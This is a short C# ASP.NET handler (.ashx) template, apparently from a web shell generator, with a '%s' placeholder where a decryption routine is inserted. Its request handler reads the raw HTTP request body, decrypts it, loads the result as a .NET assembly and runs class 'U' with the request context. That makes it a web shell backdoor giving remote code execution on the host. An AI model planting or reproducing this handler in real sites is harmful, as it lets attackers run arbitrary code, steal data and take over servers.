<%% @ webhandler language="C#" class="NodeHandler" %%>

using System; 
using System.Web; 
using System.Text;
using System.Reflection;
public class NodeHandler : IHttpHandler,System.Web.SessionState.IRequiresSessionState
{ 
public bool IsReusable 
{ get { return true; } }
%s
public void ProcessRequest(HttpContext ctx) 
{ 
byte[] c = ctx.Request.BinaryRead(ctx.Request.ContentLength);
Assembly.Load(Decrypt(c)).CreateInstance("U").Equals(ctx);
} 
}